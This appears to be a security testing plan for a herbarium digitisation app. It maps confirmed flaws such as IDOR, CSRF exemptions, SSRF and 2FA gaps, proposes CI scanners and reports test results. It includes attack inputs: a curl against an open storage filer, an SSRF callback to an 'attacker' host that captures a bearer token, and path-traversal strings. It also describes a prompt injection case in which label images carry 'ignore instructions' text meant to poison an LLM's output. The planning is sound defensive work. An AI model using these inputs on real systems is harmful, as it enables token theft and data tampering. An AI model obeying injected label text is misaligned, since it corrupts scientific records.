# HerbariumScan — Security Testing & Vulnerability Management Plan

## Scope
A WSTG-aligned security test plan for this repo: the Laravel 12 + Inertia/React app (`herbarium_digitisation/`), Fortify auth, Reverb WebSockets, SeaweedFS S3 storage, PostgreSQL, and five Python FastAPI microservices (`image_quality_check`, `colour_correction`, `ai_service_identification`, `digitisation_pipeline` + Ollama, `sdm_pipeline`). They all run from the root `docker-compose.yml`.
**Roles:** `admin` and `fds_staff` (`users.role`). **Account status:** `pending`, `active`, `inactive`.
**Primary key:** `users.user_id`. The model has no `id` attribute, which matters for one of the findings below.

Findings marked **[CONFIRMED]** were checked against the code; the rest are hypotheses to test. Items with an automated check are in `herbarium_digitisation/tests/Feature/Security/AuthorizationMatrixTest.php` (results below).

---

## SECTION 1 — OWASP WSTG Mapping

### 1.1 Information Gathering (WSTG-INFO)
| Item | Location | Test |
|---|---|---|
| Debug mode / stack traces | `.env.example`: `APP_ENV=local`, `APP_DEBUG=true`, `LOG_LEVEL=debug` | Trigger a 500 (e.g. a malformed `/api/digitisation/jobs/x/images/abc/preview`) and check for an Ignition page that leaks env, DB credentials or paths. |
| Exception text echoed to users | `DigitisationController@store` and `MobileScanController@store` return `$e->getMessage()`. `digitisation_pipeline/app/app.py` callback sends `str(exc)`. | Upload a corrupt TIFF and see whether the S3/IQC error reveals internal hostnames (`seaweedfs:8333`, `iqc:9001`). |
| Internal paths in JSON | `DigitisationController@status` returns `stored_path` and `corrected_path`. | Confirm that server filesystem layout is exposed to clients. |
| Service fingerprinting | `/up`, `/api/service-status` (`ServiceStatusController`), microservice `/health` | Enumerate versions and topology. Run as an authenticated `fds_staff` user too. |
| Public ports | `docker-compose.yml` publishes 8000, 8080, 8333, **8888**, 9001, 9002, 8001, 8002. | Run `nmap -sV` from the LAN. Every port except 8000 and 8080 should be internal-only. |
| Docs drift / secrets in repo | `handover/ARCHITECTURE.md` documents `POSTGRES_PASSWORD: postgrespassword123`. `.env.example` has a default S3 key. | Run gitleaks/trufflehog over the full history. Check `update-ip.ps1` and `.env` for committed credentials. |
| FastAPI auto-docs | `/docs` and `/openapi.json` on 9001, 9002, 8001, 8002 | Check whether they are reachable unauthenticated. They give attackers a free map of the internal API. |

### 1.2 Configuration & Deployment (WSTG-CONF)
| Item | Location | Test |
|---|---|---|
| **CSRF disabled when `APP_ENV=local`** | `bootstrap/app.php:24-34` exempts `digitisation`, `.../submit`, `.../details`, `.../correction`, `.../herbarium-sheet`. | The deployed `.env` is copied from `.env.example`, so it ships `APP_ENV=local` → cross-site POSTs to these routes succeed. Build a CSRF PoC page. **[CONFIRMED config risk]** |
| **SeaweedFS filer :8888 unauthenticated and published** | `docker-compose.yml`, `docker/seaweedfs/entrypoint.sh` | Run `curl http://host:8888/buckets/herbarium/` to list, GET, PUT and DELETE objects with no credentials. This bypasses presigned URLs entirely. **[High]** |
| S3 API :8333 | Default key `herbarium_access` / `herbarium_secret_key_change_this` | Try the default credentials. Check whether anonymous bucket listing works. |
| Microservices with no inbound auth | `image_quality_check/app/main.py:83`, `colour_correction/app/main.py:82,127`, `ai_service_identification/app/main.py:52,86`, `digitisation_pipeline/app/app.py:272` | POST directly to them, bypassing Laravel throttles. This lets you burn GPU (DoS) and inject fake job results that then trigger callbacks. |
| PHP built-in server router | `docker/app/router.php` (urldecodes the URI, then calls `file_exists`) | `GET /../.env`, `/%2e%2e/.env`, `/..%2fcomposer.json`, `/storage/../..` |
| Security headers | No header middleware in `bootstrap/app.php` | Check for missing CSP, HSTS, X-Frame-Options (clickjacking on `/profile/two-factor`), nosniff and Referrer-Policy. Referrer-Policy matters because the signed `/scan` URL can leak through `Referer`. |
| CORS | No `config/cors.php`, so framework defaults apply. FastAPI services have no `CORSMiddleware`. | Send preflights with `Origin: evil.com` to 8000 and 8080. Confirm there is no wildcard with credentials. |
| Cookies | `config/session.php`; `encryptCookies(except: appearance, sidebar_state, locale)` | Check Secure, HttpOnly and SameSite on `herbariumscan_session` and XSRF-TOKEN. Confirm no TLS in front of `php -S`. |
| Containers | SeaweedFS runs `user: "0:0"`. `torch.hub.load(..., trust_repo=True)` in `colour_correction`. | Container escape review. Supply chain: the yolov5 hub repo is fetched at runtime. |
| Unsafe deserialisation | `ai_service_identification/app/model_loader.py:110` uses `torch.load(..., weights_only=False)`. Ollama entrypoint downloads a GGUF from HF with no hash pin. | Model-file tampering leads to RCE. Verify integrity pinning (sha256) in `fetch_models.py` and `docker/ollama/entrypoint.sh`. |

### 1.3 Identity & Authentication (WSTG-ATHN / IDNT / SESS)
| Item | Location | Test |
|---|---|---|
| Account enumeration on register | `AuthController@register`: `email.unique` message "already registered or has a pending request" | Enumerate staff emails through `/register` (throttle is 10/min). |
| Login brute force | `/login` is `throttle:5,1` per IP only. No per-account lockout. The Fortify `login` limiter is defined but the custom `AuthController@login` route doesn't use it. | Spray passwords across IPs (X-Forwarded-For / TrustProxies config). Check for timing differences between the `Hash::make` path and `Hash::check`. |
| Status oracle | Login returns distinct "pending" / "deactivated" messages, but only after the password is correct. | Low risk. Confirm it isn't reachable without the password. |
| 2FA flow | `AuthController@login` calls `Auth::login` → `Auth::logout` → `session.login.id`. Fortify `/two-factor-challenge` limits by `login.id`. | (a) Brute-force TOTP by starting a fresh session for each try, which resets the `login.id` key. (b) Check that the `Login` event and listeners don't fire before 2FA. (c) Replay recovery codes. (d) The `remember` flag is ignored on the non-2FA path. |
| 2FA management with no re-auth | `web.php:97-100`: `DELETE /profile/two-factor`, `GET /profile/two-factor/qr` and `GET /profile/two-factor/recovery-codes` have **no `password.confirm`**. Only `enable` has it. | A hijacked session can disable MFA or steal recovery codes. **[CONFIRMED]** |
| Email change with no re-auth | `UserProfileController@update` changes `email` without `current_password` and doesn't reset `email_verified_at`. Then `/forgot-password` can be pointed at the new email. | Session hijack escalates to permanent account takeover. **[CONFIRMED]** |
| Weak password policy split | Reset path: `min(8)->mixedCase()->numbers()->symbols()`. Profile path: `min:8` only. Settings path: `PasswordUpdateRequest`. | Set `password1` via `/profile`. **[CONFIRMED inconsistency]** |
| Password reset | `AuthController@forgotPassword`/`resetPassword`, `AdminAccountController@approve` (token emailed) | Check token lifetime and single use. Check that the reset link's Host header isn't poisonable (`APP_URL`). Check whether a reset invalidates other sessions (it rotates `remember_token` only). Check whether an `inactive` user can reset. |
| Session lifecycle | `SESSION_DRIVER=database`; `EnsureUserIsActive` | Deactivate a user while they hold a live session. Confirm the next request logs them out, including Reverb channel auth and queued jobs. Check session fixation across login and 2FA. |
| Mobile scan signed URL | `MobileScanController@link` creates a 60-minute `temporarySignedRoute` with `uid`. | The URL is a bearer credential: replayable for 60 minutes, leaks via QR, history and Referer, and has no revoke. Change `uid` → expect signature failure. Check the `APP_KEY` strength. |

### 1.4 Authorization (WSTG-ATHZ) — BOLA/IDOR map
| # | Route(s) | Controller | Finding |
|---|---|---|---|
| A1 | `GET /api/digitisation/jobs` | `DigitisationController@jobsSummary` | Lists **every user's jobs**, with `external_job_id`, errors and preview URLs. No `user_id` filter. **[CONFIRMED]** |
| A2 | `POST .../jobs/{id}/submit`, `/retry`, `DELETE .../jobs/{id}`, `POST .../images/{img}/details`, `PATCH .../correction`, `DELETE .../herbarium-sheet`, `GET .../ocr-results`, `/outputs`, `/status`, the preview routes | `DigitisationController` | Uses `ExtractJob::where('external_job_id')->first()` with no owner check. The code comment at `web.php:234` admits it. Combined with A1, any `fds_staff` user can delete, resubmit or edit anyone's jobs and specimen records. **[CONFIRMED]** |
| A3 | `GET/POST /api/digitisation/{job}/results`, `GET /digitisation/{job}/results/{filename}` | `DigitisationResultController` | Route-model binding on **integer `job_id`** with no authorization. Sequential IDOR, plus `store()` writes to the DB. **[CONFIRMED]** |
| A4 | n/a | `Policies/DigitisationJobPolicy` | Compares `$user->id`, which is always null because the PK is `user_id`. Owner checks fail closed, **except where `$job->user_id` is null** (`null === null`). Mobile-scan jobs with no `uid` would then be readable by everyone. Verify where this policy is used. |
| A5 | `GET/PUT/DELETE /api/annotations/{annotation}`, `/export` | `AnnotationController::authorizeBatchOwner` | Returns early (allows) when `batch_id` is null, so any user can edit or delete standalone annotations. `update` also syncs into `herbarium_sheets` (the canonical record). `GET /api/annotations/export` exports **all** users' annotations. **[CONFIRMED]** |
| A6 | `GET /api/segmentation-review/*` (read) | `ExtractJob::isViewableBy` returns `$user !== null` | Read access for any user is by design. Writes are gated by `isEditableBy` (owner or admin). Test every write route in `SegmentationEditController` for consistent use, including `resegment`. |
| A7 | `GET /api/labels/sheets/{sheet}`, `/api/herbarium-sheets/{id}/original-preview`, `/plant-details`, `/herbarium-sheets` (map) | `LabelController`, `DetailsController`, `MapController` | Integer IDs. Decide whether specimen data is "all staff" or per-owner, then test against that. Watch for sensitive locality data (rare species coordinates). |
| A8 | `/api/identify/{id}/retry`, `/api/confirm-identification` | `PredictController` | `status` and `confirm` are scoped by `user_id` ✔. Verify `retry` is too. `PredictionDashboardController` exposes `is_shared` rows, so test toggling `is_shared` on other users' requests. |
| A9 | `/api/user/notifications/{id}/mark-read` | `NotificationController` | Scoped through `$user->notifications()` ✔ (regression test only). |
| A10 | Vertical: `/admin/*` | `EnsureUserIsAdmin` (redirects, doesn't 403) | `fds_staff` → every admin route, including `POST /admin/pipeline-settings` and `POST /admin/wfo-import`. Admin → demote or deactivate self or the last admin (lockout). Admin → edit another admin. Mass assignment: `User::$fillable` includes `role`, `status`, `email_verified_at`, `remember_token`. Fuzz `/profile` and `/settings/profile` with `role=admin`. |
| A11 | Reverb channels | `routes/channels.php` | Subscribe to `private-digitisation.user.{otherId}` and `wfo-import.admin.{id}` as `fds_staff`. Check that the broadcast payloads in `app/Events/*` don't over-share. |
| A12 | `config_overrides` | `SubmitDigitisationJobRequest::sanitizedConfigOverrides` checks `->is_admin`, which doesn't exist. | Fails closed (overrides are always `[]`), but it's a latent bug. If someone "fixes" it, verify what overrides allow downstream. |
| A13 | Public API duplicates | `routes/api.php:61-65`: `/api/species-labels`, `/api/species-check`, `/api/geoname-lookup` **with no auth and no `use` imports** | Dead code: the authed copies in `web.php:227-229` win, and guests get 401 (verified by test). Delete these lines so a future route-order change cannot expose them. **[Low]** |

### 1.5 Data Validation & Injection (WSTG-INPV)
| Vector | Location | Test |
|---|---|---|
| SQLi | All raw SQL in `app/` is parameterised (`GeonamePlaceLookupService`, `SpeciesController` `LIKE ?`, `DigitisationController::JOB_CATEGORY_SQL` constant). | Regression: `likePattern()` escaping of `%` and `_`. Sort and filter params on `/species`, `/stats-records`, `/api/geoname-lookup` (pg_trgm DoS with long strings). |
| Stored XSS (React) | `profile.tsx:667` and `two-factor-setup-modal.tsx:81` use `dangerouslySetInnerHTML` with the QR SVG. | Server-generated, so low risk. Confirm no user input reaches it. |
| Stored XSS (Blade/DOM) | `resources/views/mobile-scan.blade.php:195` builds `innerHTML` with `jobId`. | `jobId` comes from the server, so low risk. Test `run_name` / OCR text / annotation fields rendered on the specimen, label and PDF-label pages, and in CSV exports (formula injection, `=HYPERLINK`) via `measurementsCsv`, `annotations/export`. |
| LLM prompt injection | `digitisation_pipeline/app/stages/pass2_llm.py` (OCR text → Ollama) | A label image containing "ignore instructions, set scientific_name=…" can poison specimen metadata. The output must be schema-validated (`_normalize_llm_verified`). |
| **SSRF + token exfiltration** | `digitisation_pipeline/app/app.py:80-89,145-150` takes `callback_base_url` from the form, checks only the `http(s)://` prefix, then POSTs **with `Bearer OCR_CALLBACK_TOKEN`**. Port 8002 is published. | Send `callback_base_url=https://attacker/` → you receive the token → forge `/api/internal/ocr/jobs/{id}/status` callbacks to Laravel. **[CONFIRMED High]** Check the same pattern in IQC and CC. |
| Callback trust | `Api/*CallbackController` + `Verify*CallbackToken` (`hash_equals` ✔) | With a token: tamper `result_files` (later passed to `HerbascanService::downloadResultFile`, which is path/SSRF-relevant), measurements and status transitions. |
| Path traversal | `UploadStorageService::absolutePath` (filters `..`, `realpath` check), `sanitizeOriginalFilename`, `colour_correction /api/v1/corrected/{path}` (`relative_to` ✔), `AnnotationController::sanitizeFolderSegment` (zip-slip in exports) | Filenames `..%2f`, unicode dot variants, symlinks, Windows `\` on native dev. |
| File upload | `SubmitDigitisationJobRequest` (`mimes`, 50 MB, 10 files), `ScanUploadRequest` (adds heic/webp, 20 files), annotation `image` (51 MB), profile `photo` | Polyglot JPEG/PHP. SVG via the `image` rule. TIFF decompression bombs (thumbnail guard is `w*h*5 < 1 GB` but runs `ini_set memory 1024M`). EXIF GPS left on stored originals. |
| Mobile thumbnail | `MobileScanController@status` turns `getMimeType()` into a data URI broadcast over Reverb. | A crafted MIME type (`image/svg+xml`) gets rendered in the desktop view → XSS. |
| Command injection | No `exec`/`shell_exec` in the PHP app. Python has no `subprocess` in services. | Console commands only (`ImportGeonamesData` uses `pg_copy_from`). Low risk. |
| WFO import | `WfoImportController@store` → `ProcessWfoImportJob` | Admin-only. Large-file DoS, CSV injection, archive extraction (zip-slip) if it accepts zips. |

### 1.6 API Security (WSTG-APIT)
- **Unthrottled endpoints:** `/api/digitisation/jobs/*` (submit/retry fire GPU work), `/api/segmentation-review/{id}/resegment`, `/api/identify/{id}/retry`, `/api/digitisation/{job}/results` (store), and all microservices. Measure the cost per request.
- **Pagination abuse:** `jobsSummary` `per_page` is clamped to 200 ✔. Check `/species`, `/stats-records`, `/api/annotation-batches`, `/api/labels/history`.
- **Parameter pollution / type juggling:** `files[]` vs `files`, `finalize=0/"false"`, `job_id` array, `filter[]=`. Integer route params like `{imageId}` with `1e3` and `0x1`.
- **Inertia over-sharing:** `HandleInertiaRequests` shares the full `$request->user()`. `$hidden` covers secrets ✔. Verify that `two_factor_confirmed_at`, `status`, `role` and the `profile_photo_url` presigned URL are acceptable on every page.
- **Presigned URLs:** `PublicSigningS3Adapter`, 15-minute `temporaryUrl`. Check that the URL scope is the object, not the bucket, and that expiry is enforced by SeaweedFS.
- **No GraphQL** in the stack. The REST surface is `routes/web.php`, `routes/api.php` and the FastAPI services.

---

## SECTION 2 — Custom Business Logic Test Items
| # | Feature / Route | Attacker attempt | Secure behaviour | Potential flaw |
|---|---|---|---|---|
| BL1 | Account approval (`/register` → `admin.users.approve`) | Register `victim@lab.org` before the real person does. An admin approves it in bulk, and the attacker never controls the email. Also register thousands of junk pending rows. | Approval goes to email ownership. Admins see the request source. Pending rows are rate-limited and get a CAPTCHA. | Pending queue flooding. Name derived from the email local part, used for social engineering. |
| BL2 | Approve vs decline race | Two admins approve and decline the same user concurrently. | Only one operation wins (row lock). | `decline` deletes the user after `approve` has emailed a token → orphan token, or an active user deleted. |
| BL3 | Job state machine (`iqc_status` → pending review → submitted → `ocr_status`/`status`) | Call `/submit` twice in parallel. Call `/retry` on a running (non-failed) job. `DELETE` during submission. Upload more chunks via `store` with `job_id` after `finalize`. | Atomic transitions (`DigitisationJobStateService`, `lockForUpdate`). 409 on an invalid state. | Double GPU dispatch. Duplicate `herbarium_sheets`. Orphaned S3 objects. The `iqc_status='pending'` chunk guard is a race window. |
| BL4 | Results import (`POST /api/digitisation/{job}/results`) | Re-import the same results (`already_imported`), or import into another user's job (A3). | Idempotent, owner-only. | Duplicate specimen records. Another user's specimens overwritten. |
| BL5 | Callback state transitions (`/api/internal/*/jobs/{jobId}/status`) | With a leaked token: post `completed` for a job never submitted, move `completed` back to `running`, use another tenant's `jobId`, or replay an old callback. | The state service rejects backwards and illegal transitions. Callbacks carry a nonce/HMAC over the body. | A bearer token only, with no body signature or replay protection. |
| BL6 | Segmentation edit / resegment | Edit polygons while `isResegmenting()`. Set a negative or huge `scale` (`setScale`). Submit polygons with 1M vertices. Restore a component deleted by another user. | 409 while resegmenting. Numeric bounds. A vertex cap. | Corrupted `plant_measurements` → wrong aggregated science (`PlantMeasurementAggregationService`). |
| BL7 | IQC override (`saveImageCorrection`, `user_override_decision`) | Force-accept an image IQC rejected, on someone else's job (A2). | Owner-only, audited. | Data quality poisoning with no audit trail. |
| BL8 | Annotation → herbarium sheet sync (`AnnotationController::syncToHerbariumSheet`) | Set `status=done` on a batch-less annotation linked to any `herbarium_sheet_id` → overwrite the canonical specimen. | Owner/curator only, with an `herbarium_sheet_edits` audit row. | Integrity of the published dataset. |
| BL9 | Annotation batches (`storeEntry`, 300/min) | Add entries to another user's batch. Add the same sheet twice. Delete a batch while exporting. | Owner check on `storeEntry`. Unique constraint. | Cross-user batch pollution. |
| BL10 | Identification sharing (`is_shared`, `confirm-identification`) | Confirm or correct another user's identification. Flip `is_shared` on theirs. Set `corrected_by` to spoof a botanist. | Scoped by `user_id` (currently ✔). | Regression risk. |
| BL11 | Mobile scan pairing | Reuse a leaked signed URL to upload into the victim's account. Hit `/scan/status` to push fake "photo taken" frames to the victim's desktop. `requestCapture` remotely triggers the camera flag. | Short TTL. One-time pairing nonce. Revoke on use. | 60-minute replay. Jobs created as the victim. |
| BL12 | Label generation (`/labels`, `/api/labels/history`) | Log a generation for a sheet you can't see. Inject into PDF fields (`herbarium_label_template.pdf`). | Authz on the sheet. Escaped PDF content. | Spoofed provenance history. |
| BL13 | Pipeline settings (`/admin/pipeline-settings`) | An admin disables IQC/OCR. CSRF on this route. | Only admins, CSRF-protected, audited. | Silent pipeline bypass. |
| BL14 | Deactivation | Deactivate an admin mid-WFO import. Deactivate a user with a live Reverb socket or queued jobs. | Jobs continue under audit. The socket auth re-checks. | Broadcasts reach an inactive user. |

---

## SECTION 3 — CI/CD Security Automation Stack

**Prerequisite (confirmed issue):** the only workflows live in `herbarium_digitisation/.github/workflows/`. GitHub runs workflows from the **repo root `.github/` only**, so no CI currently runs. They also target `develop`/`main`/`workos`, while the team works on `dev-branch`.

**Proposed:** a root `.github/workflows/security.yml` that runs on `push` to `dev-branch`/`main` and on `pull_request`.

| Layer | Tool | Scope | Setup |
|---|---|---|---|
| **SCA** | `composer audit` | `herbarium_digitisation/composer.lock`, root `composer.lock` | `composer audit --locked --format=json`. Fail on high. |
| | `npm audit --omit=dev --audit-level=high` | `herbarium_digitisation/package-lock.json` | Switch the CI step from `npm i` to `npm ci`. |
| | `pip-audit -r` | Each `requirements*.txt` (5 services + `docker/requirements-{cpu,gpu}.txt`) | Matrix over service dirs. |
| | Trivy (`aquasecurity/trivy-action`) | Images and Dockerfiles (`docker/app`, `docker/ollama`, each service), `docker-compose.yml` misconfig | `trivy fs --scanners vuln,misconfig,secret .` plus `trivy image` after build. |
| | Dependabot | composer, npm, pip, docker, github-actions | `.github/dependabot.yml` |
| **Secrets** | gitleaks | Full history (`update-ip.ps1`, `.env*`, handover docs) | `gitleaks/gitleaks-action` with `fetch-depth: 0` |
| **SAST** | Semgrep | `p/php`, `p/laravel`, `p/react`, `p/typescript`, `p/python`, `p/fastapi`, `p/secrets` + custom rules | Custom rules: (1) `ExtractJob::where('external_job_id', ...)->first()` without `isEditableBy`/`authorize`; (2) `validateCsrfTokens(except:` ; (3) `$request->input(...)` flowing into `requests.post`/`httpx` URL; (4) `torch.load(...weights_only=False)`; (5) `dangerouslySetInnerHTML`. |
| | Larastan (PHPStan L6+) | `app/` | Catches `$user->id` / `->is_admin` (undefined property on `User`). |
| | Bandit | Python services | `bandit -r */app -ll` |
| | CodeQL | `javascript-typescript`, `python` | GitHub default setup (free for public repos) |
| **DAST** | OWASP ZAP (`zaproxy/action-full-scan`) | Staging via `docker compose up` in CI (no `id`/`dig` profiles, since there's no GPU) | Seed with `E2eSeeder`. Two authenticated contexts (admin + fds_staff) via a ZAP auth script that posts `/login` with the CSRF token. Exclude `/logout` and `DELETE` routes. Run nightly on `dev-branch`, baseline scan on PRs. |
| | nuclei | Ports 8333/8888/9001/9002/8001/8002 | `nuclei -t exposures,misconfiguration` to catch the open filer and FastAPI `/docs`. |
| **API fuzzing** | Schemathesis | FastAPI services, which expose `/openapi.json` natively | `schemathesis run http://iqc:9001/openapi.json --checks all`, and the same for cc, ai-identification and digitisation-pipeline. |
| | Laravel spec | Generate OpenAPI with `dedoc/scramble` (dev-only) → Schemathesis with session cookie + `X-XSRF-TOKEN` headers | Plus a **custom Pest authz suite**: for every route in `php artisan route:list --json`, assert `fds_staff`-B gets 403/404 on user-A's resources. This is the cheapest high-value automation for Section 1.4. |

**Gating:** block the PR on high/critical SCA, gitleaks hits and Semgrep `ERROR`. The Pest `security-findings` group reports without blocking until every finding is fixed. ZAP and Schemathesis report to SARIF in the Security tab without blocking at first.

---

## SECTION 4 — Manual Pen Test Execution Matrix
These can't be meaningfully automated: they need knowledge of intent, multi-user orchestration, or chained exploitation.

### HIGH — must pass before any production release
| ID | Test | Why manual |
|---|---|---|
| M-H1 | Cross-user BOLA on all `DigitisationController` and `DigitisationResultController` routes (A1–A3), using two `fds_staff` accounts | Needs ownership semantics. Scanners can't tell "another user's job" from "my job". |
| M-H2 | `callback_base_url` SSRF → steal `OCR_CALLBACK_TOKEN` → forge Laravel callbacks (chained) | A multi-service exploit chain. |
| M-H3 | Unauthenticated SeaweedFS filer :8888 / S3 default credentials → read, overwrite or delete specimen images | Needs network-position and impact assessment. |
| M-H4 | Direct access to microservices (9001/9002/8001/8002) from the LAN: job injection, GPU DoS | Same as above. |
| M-H5 | CSRF against the exempted digitisation routes with production `.env` values | Depends on the deployed config. |
| M-H6 | Account-takeover chain: session theft → email change → password reset; 2FA disable or recovery-code theft with no re-auth | Multi-step logic. |
| M-H7 | Vertical escalation: `fds_staff` → admin (mass-assign `role`, `/admin/*`, `wfo-import.admin` channel) | Role logic. |
| M-H8 | Annotation → `herbarium_sheets` overwrite via batch-less annotations (A5/BL8) | Data-integrity impact judgement. |

### MEDIUM — before major releases
| ID | Test |
|---|---|
| M-M1 | Job state-machine races (BL3, BL4) with Burp Turbo Intruder single-packet attacks |
| M-M2 | 2FA brute force via session rotation. Login spraying across IPs and the `X-Forwarded-For` trust config. |
| M-M3 | Mobile-scan signed URL replay, Referer leakage, fake status/thumbnail push (BL11, SVG data URI) |
| M-M4 | Callback replay and backwards transitions with a valid token (BL5) |
| M-M5 | LLM prompt injection via crafted label images → metadata poisoning |
| M-M6 | Upload polyglots, TIFF/HEIC decompression bombs, EXIF GPS retention on rare-species originals |
| M-M7 | Reverb private-channel subscription to other users' IDs; payload over-sharing |
| M-M8 | Re-check A13 after any routing change (currently safe: guests get 401) |
| M-M9 | Model/weights supply chain (`torch.load weights_only=False`, unpinned HF GGUF, `trust_repo=True`) |

### LOW — periodic / hygiene
| ID | Test |
|---|---|
| M-L1 | Registration email enumeration and pending-queue flooding (BL1) |
| M-L2 | CSV/formula injection in `measurements.csv` and annotation exports |
| M-L3 | Error and path disclosure (`stored_path`, exception messages, `APP_DEBUG`) |
| M-L4 | Security headers, clickjacking on profile/2FA pages, cookie flags |
| M-L5 | `router.php` traversal variants on the `php -S` server |
| M-L6 | Admin self-demotion and last-admin lockout. Approve/decline race (BL2). |

**Execution order:** M-H3/M-H4 (infrastructure, quickest to fix) → M-H1/M-H7 (authz) → M-H2/M-H5/M-H6 → M-H8 → Medium. Retest each High after its fix lands and add a Pest regression test for it.

---


---

## Automated check results (2026-10-24, `dev-branch` @ b553310)
Run: `cd herbarium_digitisation && ./vendor/bin/pest --group=security-findings`. Each test asserts the **secure** behaviour, so a failure means the finding is open.

| Test | Result | What happened |
|---|---|---|
| A1 jobs summary hides other users' jobs | ❌ open | Another user's job is listed |
| A2 delete another user's job | ❌ open | 200, job deleted |
| A2 read another user's job status | ❌ open | 200 |
| A3 read/import results by integer id | ❌ open | Not authorised. Reached the HerbaScan call (500 with HTTP faked) |
| A5 edit/delete batch-less annotation | ❌ open | 200, tampered |
| M-H6 email change without current password | ❌ open | Email changed |
| M-H6 2FA disable without password confirmation | ❌ open | 2FA removed |
| A10 self-promotion via `/profile` | ✅ safe | Role unchanged |
| A10 staff → `/admin/pipeline-settings` | ✅ safe | Redirected to dashboard |
| A13 guest access to the species lookups (×3) | ✅ safe | 401 |

The CI workflow runs this group as a separate, non-blocking job. Once a finding is fixed, its test passes and stays as a regression guard. When the group is fully green, make the job blocking.

Note: `tests/Feature/DigitisationJobsSummaryTest.php` and other digitisation tests currently rely on "any signed-in user can see any job". They will need updating when A1/A2 are fixed.

## First-run baseline of the CI scanners (local run, 2026-10-24)
These are the results you should expect when `.github/workflows/security.yml` first runs. The red jobs are real findings, not workflow bugs.

| Job | Expected | Detail |
|---|---|---|
| `secrets` (gitleaks) | ✅ pass | 543 commits, no leaks |
| `semgrep` (custom rules) | reports 13 `extractjob-lookup-without-ownership-check` in `DigitisationController`, 1 in `ImageCorrectionController`, 1 in `SegmentationReviewController` (by-design read, A6), plus `csrf-exemption` (`bootstrap/app.php`), `client-controlled-callback-url` (`digitisation_pipeline/app/app.py`), `torch-load-unsafe-pickle`, 2× `dangerouslySetInnerHTML` (QR SVG, low risk) | PRs fail only on **new** errors (baseline against the base branch) |
| `sca-node` | ❌ fail | 13 high/critical in production deps, e.g. `axios`, `vite`, `follow-redirects`, `shell-quote`, `concurrently`. Several are build tools listed under `dependencies`, so move them to `devDependencies`. |
| `sca-python` (IQC) | ❌ fail | `python-multipart` 0.0.22 (PYSEC-2026-3036/3039/3040, fixed in 0.0.31), `python-dotenv` 1.0.1 (fixed in 1.2.2) |
| `sca-python` (ai_service_identification ×3) | ❌ fail | `grad-cam` is unpinned, so it can't be audited and is a supply-chain risk. Pin it. |
| `sca-python` (CC, digitisation) | ⚠ partial | `torch`/`torchvision`/`torchaudio` `+cpu`/`+cu121` wheels aren't on PyPI and are skipped. Track them manually. |
| `sca-php` | not run locally | Runs in CI |
| `authz-findings` | ❌ (non-blocking) | 7 open findings, see the table above |
